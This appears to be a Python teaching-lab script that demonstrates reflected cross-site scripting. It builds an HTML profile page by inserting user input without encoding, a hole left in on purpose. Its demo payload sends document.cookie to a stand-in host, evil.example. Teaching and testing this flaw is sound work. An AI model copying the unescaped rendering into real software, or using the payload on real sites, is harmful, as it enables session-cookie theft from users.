#!/usr/bin/env python3
"""
❌ VULNERABLE HTML rendering — LAB ONLY. Pure Python 3 stdlib, offline, no deps.

CROSS-SITE SCRIPTING (XSS). User input is concatenated into an HTML response WITHOUT output encoding,
so a payload like <script>...</script> survives into the page and would execute in a victim's browser.
No Content-Security-Policy either. This renders the HTML string deterministically (no browser needed)
so you can see the payload survive verbatim.

Backs ../../XSS.md.  Run:  python3 vulnerable_render.py
"""

CANARY = "CANARY-7F3A"


def render_profile(display_name):
    # BUG: raw interpolation into HTML; no encoding, no CSP
    return (
        "<!doctype html><html><head><title>Profile</title></head>"
        f"<body><h1>Welcome, {display_name}</h1>"
        f"<p>cookie(demo)={CANARY}</p></body></html>"
    )


def script_executes(html):
    # crude check: an unescaped <script> tag made it into the markup
    return "<script>" in html.lower()


if __name__ == "__main__":
    payload = "<script>fetch('//evil.example/?c='+document.cookie)</script>"
    html = render_profile(payload)
    print("[*] rendered HTML (reflected):")
    print("   ", html)
    print(f"\n[*] attacker <script> survives into the page? {script_executes(html)}")
    print(f"\n[=] EVIDENCE: VERIFIED (lab) — the payload is reflected unescaped; in a browser it would run")
    print(f"    and exfiltrate the session ({CANARY}). Unencoded output + no CSP = XSS.")
